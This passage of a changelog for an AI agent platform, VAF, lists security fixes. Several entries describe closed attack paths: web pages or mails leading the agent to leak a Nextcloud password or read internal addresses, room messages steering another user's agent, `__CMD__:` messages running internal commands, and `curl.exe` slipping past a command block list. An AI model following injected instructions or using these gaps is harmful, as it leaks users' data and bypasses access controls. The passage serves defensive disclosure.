  time too. Sign-ins kept in the operating system's keyring (mail, cloud and GitHub on a
  desktop) are not in those stores: they are protected by the login and entered again on a
  new machine. Under a master passphrase (`VAF_MASTER_PASSPHRASE`) the recovery note says to
  keep the passphrase as well. It is now an `age` key with a checksum, so a mistyped
  character is reported.
  Existing recovery keys keep working for what they covered; `vaf secure status` says what they do not, and
  `vaf secure renew-recovery-key` (in a terminal, with the admin password) replaces one.
  A backup written before a renewal opens with the key it was written for, not with the new
  one. A version 1 key never opened backups at all: they open only on the machine that wrote
  them, and `vaf backup create` says so. Write a new backup after a renewal.
- **Host access is given per account.** `host_bash` and `python_exec` run on this computer as
  the user VAF runs as, outside every sandbox. A regular account now gets them only when the
  admin ticks them in user management, like `ssh` and `ftp`; the Standard and Read-only presets
  and an account without a tool list leave them out, and such an account works in its sandbox
  environments. Admins keep them. Accounts whose saved list already names them keep them until
  the admin unticks them.
- **The agent can no longer use VAF's terminal commands as the machine owner.** The terminal
  door let every caller without a terminal through, and the agent's shell (`host_bash`,
  `python_exec`) has none, so any account's agent could run `vaf session export`,
  `vaf outbox send` or `vaf secrets` as the owner. Commands VAF starts for the agent are now
  marked, and `vaf run`, the `session`, `inbox`, `outbox`, `secrets`, `ssh`, `ftp` and `env`
  groups, `vaf users` refuse them. The agent has its own tools for all of these.
- **Setting up a server replaces the published database passwords.** `vaf server provision`
  (which the server installer runs) now gives both database roles random passwords when the
  database is reachable, verified before they are saved. If it cannot reach the database it says
  so and names `vaf secure rotate-db`; a run that stops part-way names what was replaced and what
  was not, and a password that was changed but did not verify, or that the config did not save,
  is printed with the config key to save it under. `vaf secure rotate-db` does the same.
- **Changing an account in the database no longer signs anyone in.** Accounts live in the
  same database as the memories. Whoever could write it (with the database password, which
  stays a published default until `vaf secure rotate-db`) could put in their own password,
  clear the 2FA and sign in as admin. Each account now carries a seal under a key that only
  VAF's own key store holds. A changed account cannot sign in, keeps no token and no tool
  rights, and shows up in the security log. Existing accounts are sealed once at the first
  start after the update. Deleting every admin in the database no longer reopens the first-run
  setup either: after a lost database, the admin is set up again with `vaf setup` in a terminal.
- **A password alone no longer opens the API.** After a correct password and before the 2FA
  code, the login hands out a short step token for the 2FA screens. The server's check read a
  field that token never carries, so the token opened every other route as well, and the
  second factor protected only the live connection, not the API. It is now refused everywhere
  except the two 2FA screens, and on the agent rooms' door as well.
- **A device on a 172.16-31.x.x network is no longer treated as the computer itself.** The
  live connection counted that whole private range as "local", meant for Docker, but home
  and office networks use it too. A device there could connect as an admin with only the
  admin's password, and with any expired login it became the local admin. Only this
  computer counts as local now, and the connection opens only on a regular login token.
- **No request can wipe the database any more.** `POST /api/memory/init?drop_existing=true`
  had no admin check. It dropped every table, the accounts included, and with no admin left
  the first-run setup opened again for whoever came next. Nothing in VAF used the route; it is
  gone, and the schema is still created at startup.
- **The WhatsApp bridge reads audio length with a patched parser.** Baileys measures a voice
  message's length with `music-metadata` before it sends one, and the version in use could be
  made to crash the bridge or loop forever by a crafted audio file (three advisories). A new
  install of the bridge runs 11.16.1; an installed bridge gets it when its packages are
  installed again (`npm ci` in `vaf/whatsapp_node`, with VAF stopped).
- **The web interface runs on Next.js 16.4.2 and DOMPurify 3.4.17.** Next.js up to 16.4.0
  carries three advisories published on 22 October (remote code execution through the image
  optimizer with SVG files and through `use cache` functions, and a denial of service through
  Server Actions), DOMPurify 3.4.16 three more (its `SAFE_FOR_TEMPLATES`, `IN_PLACE` and XHTML
  modes). None of them reached VAF: its image optimizer is switched off, it has no Server
  Action and no `use cache` function, and its sanitizer uses none of those modes. `vaf update`
  installs the new packages and rebuilds the interface at the next start. A new install of the
  WhatsApp bridge gets follow-redirects 1.16.1 (two advisories about credential headers on
  redirects); the bridge's requests carry no credentials, so a bridge that keeps 1.16.0 is not
  exposed.

- **A certificate you configured is never replaced.** VAF used to drop it when it had fewer
  than 30 days left or lacked two extensions, serve its own instead and overwrite your settings;
  it now always serves yours and `vaf doctor` warns as it nears expiry. With TLS on and Local
  Network off, VAF no longer starts its TLS ports from certificate paths left in the
  configuration: the desktop's port runs plain on this machine only, as it does with TLS off.

- **VAF's certificate authority can only vouch for private addresses.** A newly created
  authority can sign only for private addresses, `localhost` and names under `local`,
  `home.arpa`, `internal` and `lan`, so a copy of its key cannot impersonate public sites on
  your devices. Your machine's own host name is not among them unless it is under one of those
  (a host named after a public domain would otherwise open that whole domain): open VAF by its
  address, or by `<host>.local`, which VAF's certificate now carries, where your devices
  resolve mDNS names. An existing authority is kept and keeps carrying every name, so your
  devices keep working; `vaf server ca renew` (or "Restrict to private addresses" in the
  settings) replaces it when you choose and lists the names the new one leaves out.

- **A new chat no longer starts with what the agent noted in the chat before.** When the
  agent moved to a chat with nothing saved yet (a new web chat, a contact's first message on
  WhatsApp, Telegram, Discord or mail, or a new chat of another account on the same server),
  that chat took over the previous chat's summary, its decisions, its goal and the files and
  errors noted there. They went to the model with every message and were saved as the new
  chat's own. A new chat now starts with none of it, and a chat with saved state gets back
  only its own. `clear` in the terminal app now also forgets that summary. For chats started
  in the web app or a messenger it does not fully do so yet: their saved summary comes back
  with the next message. At the first start after the update, VAF removes
  such saved copies once: every chat whose saved summary and decisions are exactly the same
  as another chat's loses them, the original included, because the two cannot be told apart.
  The messages of every chat stay. In a long chat that lost its summary this way, the agent
  goes on from the recent messages and writes a new summary the next time the conversation
  grows long. Restart VAF after updating so the fix takes effect.

- **A page check on the shared browser no longer sees another user's logins.** When
  `render_check` (the agent's and the coder's quick look at a page) ran on the shared browser,
  it opened the page in whatever the browser held: another user's logins, or after a restart
  anyone's. It now gets the same handover as the interactive browser and the browser agent:
  when someone else used the browser last, or nobody can say who did, the browser's data is
  wiped and the wipe confirmed before the page is opened, and if it cannot be confirmed
  nothing is opened and the check reports an error. While someone else is using the browser,
  the check answers that it is busy. The project files it copies into the browser for a file
  check are removed when the next person takes the browser over; before, they could appear in
  that person's file picker. A per-user browser was never affected.

- **Every part of VAF now agrees on who used the shared browser last.** The coder's page
  checks, browser runs started by workflows and the terminal app each drive the shared browser
  from a process of their own, and each kept its own idea of whose data the browser held.
  Measured: a coder's page check for one person wiped the browser while another person was
  using it and pointed their window at a different page; after such a check, that person's
  next session skipped the wipe and their file picker listed the other person's project
  files; and after a workflow's browser run, the next person's session browsed with the
  run's logins. VAF now keeps one record of who holds the browser and whose data is in it,
  which every part reads before it hands the browser over. A part of VAF that crashes while
  holding the browser does not block it. A per-user browser was never affected.

- **A browser run that waited for its turn keeps the shared browser to itself.** When two
  browser runs queued for the shared browser, the second one drove it after the first ended
  while VAF already treated the browser as free: another person's browser window (for example
  the one the first run had taken over, reopening on its own) got the browser in the middle of
  that run, with that person's logins and files, and a page check could open a page in it. A
  run now holds the browser against everything else in the same part of VAF from the moment
  it queues until it ends, and one that gives up waiting hands its place back. A page check
  from another part of VAF can still slip in between two runs for a moment; the next run then
  waits for it and cleans the browser before it starts. An interactive browser that was
  still starting when a run began is now refused instead of opening under that run. The
  person whose browser window the first run took over gets it back when the last of the
  queued runs ends; before, the second run made VAF forget them and their window closed.

- **A browser stream ends when access to the browser ends.** When the interactive browser
  changed hands (an agent run took it over, an admin took it, the person stopped it, or a
  newer window replaced it), a viewer that kept its connection open, for example the stream
  opened in a tab of its own, went on showing the browser and could still type into it,
  including into the next person's session. The same was true of the live view of a finished
  agent run. Such a connection is now closed the moment its access ends. An agent run's live
  view now starts only once the browser has been cleaned for that run, so it no longer shows
  what was on the screen before, and deactivating an account now also ends its browser
  session and refuses it a new one (the live view of an agent run it started closes when the
  run stops, within seconds).

- **Your own browser follows a proxy or timezone change.** A per-user browser kept the proxy,
  timezone and Safe Browsing key it was created with, so one created before you set a proxy
  kept browsing without it, from your real address. It is now recreated with the current
  settings the next time it is opened after such a change; logins, history and bookmarks stay.

- **Each turn of the VAF service now starts from its own conversation and account.** VAF
  serves every chat and every account of a worker with one agent, and some of what one turn
  left behind reached the next. Each turn now says whose turn it is and which conversation it
  belongs to before it starts:
  - An agent room's turn ran inside whichever chat had been open last, with that chat's
    messages, notes and project file, and that chat's next message then carried the room's
    conversation; its tools worked in that chat's folder. It now runs in a conversation of its
    own, and what the agent notes for itself there stays with that room and that account. An
    account whose access was taken away no longer gets room turns.
  - Work a sub-agent finished for an agent room went into whichever chat had been open last,
    another account's or a contact's included, or into the next scheduled automation of any
    account. It now goes into no chat and no automation, and the next restart of VAF discards
    it. A scheduled automation takes only the results of work it started itself.
  - The summary of finished sub-agent work could run with the rights of whoever had written
    to VAF last. It now runs as the owner of the chat it is written into, not at all for a
    chat that was deleted meanwhile, and a summary for work that belongs to no chat is no
    longer shown in every open browser. When work for several chats finishes at the same
    time, each chat gets its own summary with only its own results; before, one summary in
    the last of those chats covered all of it, another account's results included.
  - The tools used in one chat were offered in the next one, another account's included.

  `vaf run --web`, which serves the web app from the terminal, is not covered yet. Restart VAF
  after updating so the fix takes effect.

- **A contact's message is always answered as a message.** A message from a contact on
  WhatsApp, Telegram or Discord that started with `__CMD__:` was not answered: it ran one of the
  web interface's internal session commands instead (reloading the AI provider, switching or
  resetting the agent's open chat). It now gets an ordinary Inbound answer, and the same text
  typed into a web chat is a chat message too: only the commands VAF queues itself are run as
  commands. Restart VAF after updating.

- **One account's message no longer answers another account's open question.** On a server
  with several accounts, one agent serves all of them. When it had asked one account
  something ("Shall I delete the old files?"), a message from any other account counted as
  the answer, so finished sub-agent work for the first account could start changes again
  without anyone answering. While a question was open, every other account's background work
  was held back as well. A question now belongs to the account it was asked of. Restart VAF
  after updating so the fix takes effect.

- **A contact no longer sees what your agent knows about you.** When the agent answered a
  contact on WhatsApp, Telegram, Discord or mail, its instructions still held a summary of
  facts from your memory, your city, country, preferences, do's and don'ts, and the folders of
  the computer VAF runs on, so a contact who asked could be told them, even with **Also use my
  general memory** switched off. A contact's turn now gets your name, your language and how to
  reach you, and the rest of what the agent knows about you only while that switch is on.
  Restart VAF after updating so the fix takes effect.

- **Your agent's answers in an agent room no longer carry your profile.** A room turn's
  instructions held a summary of facts from your memory, your city, country, preferences,
  do's and don'ts, your last message in another chat and the folders of the computer VAF runs
  on, while every member of the room, other people's agents included, reads what your agent
  writes there. A room turn now gets your name, your language, your time settings and how to
  reach you, and what its memory finds about what was said in the room, and it is told that
  everything it writes is posted to the room. An agent you set to only observe a room no
  longer posts there; before, a reply it wrote without sending it was still posted. Restart
  VAF after updating so the fix takes effect.

- **Your agent no longer reads your mail, chats, calendar, contacts, memory or files, or acts
  for you, on somebody else's word in an agent room.** When a message from another member, a
  guest agent or another account's agent wakes your agent in a room, it can read that room,
  search the web and open files in the room's shared folder, and nothing else of yours; it can
  answer in that room and write files into that folder, and do nothing else, even in a room
  where you let it act on its own: no sub-agents, no commands on your computer, no cloud,
  MCP or workflow tools, no other room, and no tool, workflow or password saved on that
  member's word. What you ask for yourself in the room still works as before. An automation
  that a room message starts follows the same rule and the room's mode. Restart VAF after
  updating.

- **git in a project folder the coding agent writes no longer runs programs that folder
  chooses.** The agent's shell can write the project's `.git`, and VAF's own git calls there
  (the final commit, history and rollback, the code review, the live diff, `/undo`) ran its
  hooks, its fsmonitor, its filters, diff and merge drivers and gpg on your computer, and
  its config could move git's work to any folder on your computer. They now run with all of
  those switched off and only ever in the project's own folder and repository; a project whose
  `.git` points somewhere else is refused. A filter your own git config sets up, such as
  git-lfs, still runs, and `vaf git` and `vaf update` behave as before. `vaf audit` refuses a
  linked worktree (`git worktree add`) unless you add `--linked-worktree`. Applications built
  on VAF get the same runner as `vaf.run_project_git`. Restart VAF after updating.
- **`vaf run --web` no longer lets a messenger contact drive your terminal.** In the terminal
  lane that hosts the web UI, a message from a WhatsApp, Telegram or Discord contact, or a mail
  the agent was to answer, ran as your own turn with all your tools and without the Inbound
  limits, and a bare `quit`, `settings`, `restart` or `/export <path>` in it acted on your
  terminal (ending the session, opening the settings menu, restarting VAF, writing a file);
  `@<path>` read a file into the turn. That lane now declines messenger and mail tasks with a
  note in the terminal: they are answered by VAF running as a service (`vaf start` or
  `vaf tray`). It also answers only your own web chats now: a chat from another account on
  your network ran there with your identity and could read your other chats, and is declined
  the same way, and so is another account opening, starting or renaming a chat in its browser,
  which used to switch your terminal into that account's chat. Saving the settings or renaming
  a chat in the browser no longer moves the terminal into an empty chat named `system`, where
  your next typed message was saved. Text that arrives from the web UI is never a terminal
  command either, not even one that looks like markup or carries terminal control characters.
  A fired timer and the report of a finished background command
  or of a sent draft are no longer run there as if you had typed them: the lane declines them
  with a note, so in the prompt interface (`vaf run --web`, or `tui_mode: modern`) a timer or a
  background command does not wake the chat any more; the full-screen app and VAF as a service
  still do. And when VAF is already running, `vaf run --web` no longer starts a second server,
  which used to start a second copy of the messenger bridges, the mail sync and the schedulers.
  Restart a running `vaf run --web` session after updating.

### Fixed

- **A finished sub-agent's summary on Telegram, WhatsApp and Discord is the summary.** The
  message VAF sent there after background work finished read "..." while the chat showed the
  real summary. It now carries the same text as the chat. Restart VAF after updating.

- **"Connect OneDrive" reaches Microsoft's sign-in page.** The OneDrive connection under
  Settings -> Connections -> Cloud Storage sent the browser to an authorize address Microsoft
  does not serve (`/oauth2/v2/authorize` instead of `/oauth2/v2.0/authorize`), so the sign-in
  could not start. A test now checks every Microsoft sign-in address VAF uses.

- **Answering a background question on Discord counts as your answer again.** When the agent had
  asked you something in the background (a thinking-mode question, or an automation that needed
  your decision) and you answered on Discord, the agent got your answer without the action it had
  proposed, what it had found or the automation's paused work, and the question stayed open, so a
  later background run could ask it again. Your answer on Discord is now handled like one in the
  web chat. The same applies to an agent you embed without a user scope. Restart VAF after
  updating so the fix takes effect.

- **A server install leaves out what only a desktop uses.** `./install.sh --server` no longer
  installs the tray icon's GTK, AppIndicator and WebKitGTK libraries, the PortAudio headers,
  the desktop window and tray packages (PySide6, pywebview, pystray, qtpy) or SpeechRecognition
  with its bundled pocketsphinx model, and on Ubuntu and Debian it installs ffmpeg without
  apt's recommendations, which brought pocketsphinx and GTK along. On Ubuntu 24.04 that is
  about 170 fewer system packages and about 1.1 GB less on disk. `vaf update` keeps the
  smaller set (`requirements-headless.txt`); an existing server keeps what it has, and
  `docs/setup/SERVER_MODE.md` names how to remove it. On a desktop the installers still
  install everything; only the start-up check no longer offers to install a missing tray or
  terminal-microphone package itself (VAF then runs without the tray icon).
- **The server service no longer calls sudo at every start.** The installed service cannot
  gain root (its systemd hardening rules that out), yet it tried to open the OS firewall at
  each start and the journal showed sudo refusing ("no new privileges flag is set"). It now
  does not try and logs one line instead: the installer and `vaf server provision` open the
  firewall from a login shell. After a change of the admitted networks, the web settings and
  `vaf server networks` say so instead of promising an automatic firewall change, and a
  repair started on a server names the commands to run instead of a sudo error.
- **Opening the firewall through ufw no longer removes Docker's firewall rules.** After
  adding its allow rules, `vaf server provision` ran `ufw reload`, which on a running ufw is
  a stop and a start. Where ufw manages the built-in chains (`MANAGE_BUILTINS=yes` in
  `/etc/default/ufw`; Ubuntu ships `no`), both flush every iptables rule that is not ufw's,
  Docker's included, and they stayed gone until Docker was restarted. ufw applies an added
  rule at once, so the reload is gone, also from a desktop start that opens the firewall.
- **The web UI connects behind a port forward, and the browser window shows that it is
  starting.** A page reached over HTTPS on a port other than the one VAF's proxy listens on
  (a forwarded port on a rented server or a VM, a NAT, a load balancer) never opened its live
  connection: it dialled the proxy's own port, so chat replies and the interactive browser
  stayed dead. It now connects through the address it was opened with. Opening the browser
  window also shows a loading screen until the browser is ready, instead of "No browser
  session yet", and gives it up after 90 seconds without an answer from the server.
- **"Create a Veyllo API key" opens the Veyllo dashboard in your language.** The button in
  the first-run wizard and the link in Settings led to the start page of veyllo.app, where no
  key is made; both open the dashboard now, after a sign-in there if needed.
- **A fresh server install works without a reboot, and its web UI starts.** Measured on a
  new Ubuntu 24.04 server with the one-line install: every page answered 502, because the
  service did not find the portable Node.js the installer had placed in `~/.vaf/node`, and
  until the first reboot VAF could not reach Docker, since the docker group the installer
  added was not active for the running service. VAF now finds the portable Node itself (the
  web UI, the WhatsApp bridge and `vaf update`), and the installer restarts the user's
  services so they get the group, unless other user services are busy: then it asks, or
  leaves it to the next reboot. The install no longer reports a
  profile switch it could not make, the `vaf` alias lands in the file your login shell
  reads, and a backup that cannot reach Docker says so instead of naming a missing
  database container. A restore leaves the portable Node in place.
- **The settings window shows its whole menu again.** With the Account tab the left column
  had grown past the window's height, and "Log out" was cut off at the bottom. The window is
  larger now (990 by 720 pixels instead of 906 by 660) and never taller than the screen.
- **A chat with an API provider that is not set up says so.** With no key for the chosen
  provider, or a provider whose setup failed, the chat answered "[Error] No response was
  produced ... context too large". It now answers with the reason ("The API provider ... is
  not set up"), and the message and the reason stay in the chat after a reload. On WhatsApp,
  Telegram, Discord and Slack such a turn now gets no reply instead of that error text, which
  went to whoever had written in.
- **The documented way to start the containers by hand no longer breaks Redis and the
  browser.** The docs showed `docker compose -f docker-compose.memory.yml up -d`, but VAF
  keeps the Redis password and the browser's stream credential in `~/.vaf/compose.env`,
  which compose reads only with `--env-file`; the command recreated Redis without a password
  (every cache call then failed) and the browser without its stream. The docs now say
  `vaf repair`, which starts the services the installation profile needs, and show the
  by-hand command with `--env-file` and the profile's service list. The installers made the
  same call on every upgrade, until VAF's next start put the password back; they now pass
  the file too.
- **Your own browser is no longer recreated after every start.** On Docker installations
  that use the containerd image store, every VAF start gave the browser and text-to-speech
  images a new identity although nothing in them had changed. The browser and text-to-speech
  containers were recreated at each start, and each person's own browser was thrown away and
  recreated the first time it was opened afterwards: logins survived, but opening it took
  longer. The images now keep their identity until their content really changes, for example
  when the browser receives its periodic security update. The first start after this update
  still recreates them one last time; from the next start on they are left alone.

## [0.1.0a33] - 2026-10-11

### Added

- **The coder can put what it built onto your server, when you ask for it.** The agent
  starts the coder with the server and folder you named, and only then does the coder get
  SSH, for that one server and that folder. The server must be one you already confirmed in
  the chat; a new one is asked about first. The SSH tool also uploads whole folders now. A web
  space with FTP works the same way: name it as `ftps://user@host/folder` and the coder gets
  FTP for that one place.
- **The agent can work with files on your web space over FTP.** Many web spaces offer FTP and
  nothing else: the agent lists what is there, uploads a file or a whole built site, downloads
  and deletes a file. It is encrypted (FTPS) unless you write `ftp://`, and then it tells you
  that the password crosses the network readable. The first connection to a server is yours to
  confirm, and a server whose certificate later changes is refused. The password is one you
  stored; the agent only ever uses its name.
- **The agent can build and test in a sandbox environment of its own.** It creates a
  container for the task (temporary, removed a day after its last use, or a project
  environment that keeps its installed packages and can work in one of your project
  folders), runs commands and edits files in it, copies results to your folders, and can
  leave a dev server running there; the chat hears back when it stops. Each environment
  chooses its network: none, only package registries through a filtering proxy, or the
  open internet, and an admin can cap that choice. Other people cannot see or use your
  environments; an admin can see, stop and delete any account's, never run anything in them. The coder works in a project environment too: give it one (or have one
  for that folder) and it builds, tests and runs its dev server inside, with the
  packages it installed there. A screenshot of what an environment serves appears
  right in the chat, with the page's console output and text. `vaf env` does all of it
  from the terminal (`vaf env create --temp`, `vaf env exec ID -- ...`, `vaf env shell ID`),
  and Settings, Connections, Sandbox environments lists yours with Stop and Delete. The
  Update and Repair dialog shows a Sandbox node next to the Docker services, grey while
  none exists or all are stopped and green while one runs; `vaf repair --check` and
  `vaf top` list it too.
- **Reach VAF over a VPN.** VAF now recognises VPN connections (WireGuard, OpenVPN,
  Tailscale, NetBird, ZeroTier) and shows their address next to the home network's in
  `vaf server status` and `vaf top`; the certificate carries it too. WireGuard and OpenVPN
  devices are admitted by default, and on Linux with firewalld the firewall now opens for
  them as well (it used to open only the home network). Tailscale and NetBird devices get in
  once you say so:
  `vaf server networks tailscale on`. `vaf server networks allow` admits another private
  network, and `vaf server vpn-only on` admits only the VPN and locks the home network out.
  Public networks are refused. The firewall follows on its own, and nothing restarts. The same
  settings are in Settings, Local Network, "Remote access (VPN)", which asks before a change
  would lock out the device you are using.

### Fixed

- **Removing a confirmed SSH server in Settings asks once more.** One click on the bin removed
  the server and its remembered host key at once, and the next connection then trusted
  whatever key the server showed. Now the first click asks and the second removes; the FTP
  servers in the same tab work the same way.
- **The built-in browser gets its security updates again.** Once its image was older than
  two weeks, every VAF start rebuilt it with a fresh Chromium and then, seconds later, put
  the old one back, so the browser stayed on an engine three versions behind and each start
  waited two and a half minutes longer for nothing. The rebuild now lasts, and the next
  starts are fast again.
- **Update and Repair no longer calls a starting container stopped.** Text-to-speech and
  the browser come up after the other containers; until then the dialog showed them as
  stopped problems and offered Repair. They now read "Starting", and Repair waits. The
  Repair button sits under the VAF node, and while it runs the connections of the
  containers it repairs turn amber, afterwards red for any that is still not working.
- **The coder has a shell while it works, not only while it plans.** Without one it could
  not install or run a checker in the middle of a task and patched around it by hand. In a
  sandbox environment it can also run a single command as root there, to install system
  packages for what it builds; nothing on your computer runs as root.
- **The coder no longer gives up after a long check.** A browser test that ran for a few
  minutes was taken for a model that had stopped answering, and the run ended half done.
  Every finished tool call now counts as work.
- **Usage is booked to the account that caused it.** What the coder, the librarian, the
  browser agent and background workflows spent for another account was booked to the
  machine owner, in Settings, Usage and in that account's budget. It now lands on the
  account the work was done for.
- **The page checks the coder makes show up in the chat.** Each look at a page got the same
  file name, so a second check overwrote the first and the chat never showed either; every
  screenshot now has a name of its own and appears in the chat.
- **`vaf doctor` no longer reports "login is not required" on every server.** The check
  read a setting that does not exist, while network mode always demands a login. It now
  reports what can really be wrong with the new VPN settings instead: an entry that is
  ignored, or "VPN only" with no VPN up.
- **The "What's new" window shows the agent again.** Its header showed a plain circle in a
  ring where the agent belongs; it now shows the same agent as the chat, in the colours of
  the light or dark theme you use.

### Security

- **A Windows program name with `.exe` no longer slips past the command checks.** The checks
  that refuse `ssh`, an FTP upload or a download piped into a shell looked at the bare name,
  so on a Windows host `curl.exe` and `ssh.exe` passed where `curl` and `ssh` were refused.
- **A folder above the home directory is refused as a work folder.** The check that keeps the
  home directory and `/` from being mounted read-write into a sandbox let `/home` through,
  which holds every account's home on the machine.
- **In server mode, the local-network check now also holds for the API, not only for the
  chat.** It looked at the address of VAF's own HTTPS proxy, which relays every device, instead
  of the device behind it. So when the access port was reachable from the internet (a forwarded
  router port, a rented server), a stranger could call the API and, on a machine that had no
  admin account yet, create one. API calls from outside the local network are refused now: the
  login screen still loads, but nothing behind it answers. The security log names the device
  instead of the proxy, for upload refusals and the room door too.
- **Only admins can read the network routes now.** The connection map listed every connected
  device's address and user name to any signed-in account, and the network status and
  access address were open the same way, although the settings tab that shows them is
  admin-only.
- **Every person's code runs in a container of their own.** The Python sandbox and the
  coder's test runs used one container for every account, running as root, with the runs
  kept apart only by folder names: one account's code could list and read another
  account's working folder and copy files out of it, and the key that lets sandbox code
  call VAF tools stood in a command line any other run could read. Each person now has a
  sandbox container of their own (non-root, no Linux capabilities, a network of its own),
  exports come only from the run's own folder, and the key travels in the run's
  environment. The sandbox now runs Python 3.12 instead of 3.11; its image (about
  1.6 GB, with Node.js, git, a compiler and a headless browser) is built in the
  background the first time VAF starts, and until it is ready a plain Python image
  stands in. The old shared container (`vaf-sandbox`), its volume and its networks are
  removed on the first start; they held only per-run scratch folders.

## [0.1.0a32] - 2026-10-06

### Fixed

- **On Windows, a workflow no longer refuses to start as "already running", and Stop finds
  every running sub-agent.** Two parts of VAF reading the sub-agent queue at the same moment
  could make one of them see an empty queue, because the read took a lock that Windows makes
  exclusive. A workflow then took its own registration for a missing one and refused, and a
  Stop could miss the task it was meant to end. Reads take no lock now and retry a moment
  that Windows briefly blocks.
- **`vaf --version`, `vaf stop` and other plain commands no longer start VAF's Docker
  services.** The `vaf` command ran `docker compose up` before every command, so checking the
  version or stopping a VAF that was not running brought up the whole stack and left it
  running. VAF now starts its services only when it starts: the desktop app, `vaf start` and
  `vaf run`.

### Security

- **The web interface runs on Next.js 16.3.8.** 16.3.5 carried a critical advisory (remote
  code execution through `next/og` image generation). VAF does not generate images that way,
  so the hole was not reachable, but the fixed version is in now; a few build-time helpers
  got their patch releases too.

## [0.1.0a31] - 2026-10-06

### Added

- **Code Audit: VAF reviews code changes and proves what it finds.** It finds real bugs,
  security holes and risky changes in what was changed, checks every finding against the
  code before reporting it (an invented one is dropped, a doubtful one is listed apart; one
  that looks right is checked again by searching the repository and its documentation, so a
  claim that something else in the code already rules out is dropped too) and
  gives each one a prompt the coding agent can work from. The coding agent now runs it on its
  own work: when its tasks are done it saves a version, reviews it and fixes what the review
  found, then reviews again, until nothing is left (at most 50 rounds, switchable by an
  admin). Ask your agent "review the code of project X" and it shows you the findings and
  asks whether the coding agent should fix them; nothing changes before you say yes. On the
  command line, `vaf audit run` reviews any git repository with your configured model
  (`--format json` for scripts, exit code 0 clean, 1 findings, 2 not fully reviewed).

### Changed

- **When your agent installs a missing program, it picks the source with care and tells
  you.** It still installs on its own when a task needs a tool your computer lacks, but it
  now looks at what is already installed first, prefers the package manager or the
  project's official download at a fixed version, checks a published checksum, keeps the
  program in your home folder and names what it installed and where in its answer.

### Fixed

- **Project history and rollback work on Windows without a separate git.** They called
  `git` by name, which is not found when only the git that VAF brings along is installed;
  they now use that one, like the rest of VAF.
- **The coding agent finds methods, React components and hooks when it searches for them.**
  Its code search looked for Python definitions only at the start of a line, so a method
  inside a class was never found, and in `.tsx` and `.jsx` files it missed everything
  written as `const name = ...`, which is how most components and hooks are defined.
- **The coding agent sees what its own steps answered.** After its first file or test step,
  the answer of every later web page fetch, web search and "task done" reached the coding
  agent as a copy of the step before it: a page it fetched or a search it ran never arrived.
  A step's answer that was corrected afterwards (a file that turned out missing after
  writing it) was lost the same way. Each step now reports its own answer.
- **Starting VAF from its icon on a Mac starts it again after it had stopped.** Every icon
  start on a Mac opens a Terminal window with the live dashboard. When VAF stopped and that
  window stayed open, the next start took the old dashboard for a running VAF: it only
  attached to it, opened no window and said nothing. VAF now counts as running only while
  it really answers, so the start goes ahead. `vaf top` no longer shows such a dashboard as
  the service either. And one faulty connection to a running VAF can no longer stop it from
  hearing a second start, which then opened the browser instead of VAF's window. When
  another program holds VAF's port, the start now says so instead of claiming it started.
- **Quitting VAF no longer ends other programs that merely carry its name.** On quit, VAF
  stopped every process whose command line contained "vaf.main" or "node ... VAF": a
  `vaf run` chat open in another terminal, other VAF tools and even the terminal command
  that asked it to stop. It now stops exactly what it started itself, with everything those
  started in turn. That also covers the WhatsApp bridge, which survived the quit on installs
  whose folder name was not "VAF" (every pip install), and it now happens on Windows too.
- **Quitting VAF stops all of its Docker containers, and quickly.** Three gaps, all on quit:
  the speech (TTS) and code sandbox containers ignored the stop signal, so every quit waited
  ten seconds for them and then killed them (speech recognition did the same while it was
  still loading); a per-user browser container kept running after
  VAF had quit (for days, measured on a Mac), because only the shared browser was part of
  the stop; and quitting while VAF was still starting could leave the speech and browser
  containers running, because the start went on after the stop. VAF now cancels its own
  start first, stops again if a start was cut short, and stops the per-user browsers it
  used (stopped, not removed, so your logins in them stay).
- **The agent can read skill files when your home folder is reached through a link.** A home
  moved to another disk and linked back (or a folder under /var on a Mac) made every file of
  a skill look like part of VAF's protected data folder, so the agent was refused them.

### Security

- **Your Nextcloud app password only goes to your Nextcloud server.** The agent reads and
  downloads cloud files by an id, and an id that was a web address was used as it was: a web
  page or a mail that got the agent to read "https://some-server/file" made it send your
  Nextcloud app password to that server. A web address is now accepted only on your own
  Nextcloud server; any other is refused before anything is sent.
- **Your agent's web fetches can no longer reach VAF itself.** On the computer VAF runs on, a
  request from that same computer counts as you. The agent's fetch tools (reading a web page,
  downloading a file, reading search results, remote MCP servers, a Nextcloud connection)
  fetched whatever address a web page, a mail or the model handed them, so a page could make
  the agent read your contacts, the account list or the settings straight from VAF, or reach
  the cloud metadata service. Every such fetch now goes through one check first: addresses on
  this computer and the metadata service are refused, every redirect is checked again, and a
  refusal shows up in the security log. Devices in your home network stay reachable, and each
  such fetch is noted in the logs; an admin can switch that off (`egress_allow_private_hosts`).
  A page one account fetched is also no longer served from the cache to another account. A
  remote MCP server an admin registered may still run on this computer. If you connected a
  Nextcloud on the same computer as `localhost`, connect it again with its network address.
- **Deactivating, deleting or restricting an account takes effect at once.** Before, it
  changed the user list and nothing else: the account stayed signed in for up to a day, a
  demoted admin kept admin rights until the next sign-in, what the account had started ran
  on, its automations kept firing, and a deleted account's running chat could use every
  tool. Now its sign-in ends at the next request, everything it has running stops (chats,
  waiting confirmations, sub-agents, background commands), and its queued messages and
  automations no longer run. Restricting its tools stops what is already running, so
  nothing finishes with the old rights. The Stop button now also closes an open
  confirmation and ends a command the agent is waiting on (`host_bash`, `python_exec`),
  including what that command started, instead of letting it run on unseen. A command the
  agent started in the background on purpose keeps running until it is stopped
  (`host_process` with `stop`).
- **You can see and take back what you allowed "always".** Settings, Connections now lists
  every tool you allowed always or for a chat and every trusted folder, each with a button
  to take it back; the agent then asks again. An admin can do the same for another account
  in the user editor, and `vaf trust --list` and `vaf trust --revoke-tool` do it on the
  command line. The security overview now shows the grants of the admin looking at it.
- **A confirmation answers only the question it was shown for.** The dialog was tied to the
  chat, not to the command, so an old dialog left open in a second tab could approve a later,
  different command with "Always". Each dialog now carries its own id, and an answer to a
  question that is no longer open changes nothing. When one tab answers, the dialog closes in
  every other tab too, a chat opened later still shows a question that is waiting, and an
  answer given faster than the agent started waiting is no longer lost.
- **A WhatsApp message that may already have arrived is never sent a second time.** When the
  bridge did not confirm a send in time, the draft counted as failed and its Send button
  stayed, so one more click could deliver the message twice. Such a draft is now marked as
  uncertain: you can only drop it after checking the chat. Pressing Send again on a message
  that already went out answers that it was sent, for mails too, instead of saying the draft
  is gone.
- **A stopped tool call no longer looks finished.** When you press Stop or a tool runs out of
  time, its bubble says the outcome is unknown instead of showing a green check, because a
  message may have left or a file may be half written.
- **Saving in an editor never overwrites a change you did not see.** When the agent, another
  tab or another program changed a file while you had it open, your save used to replace that
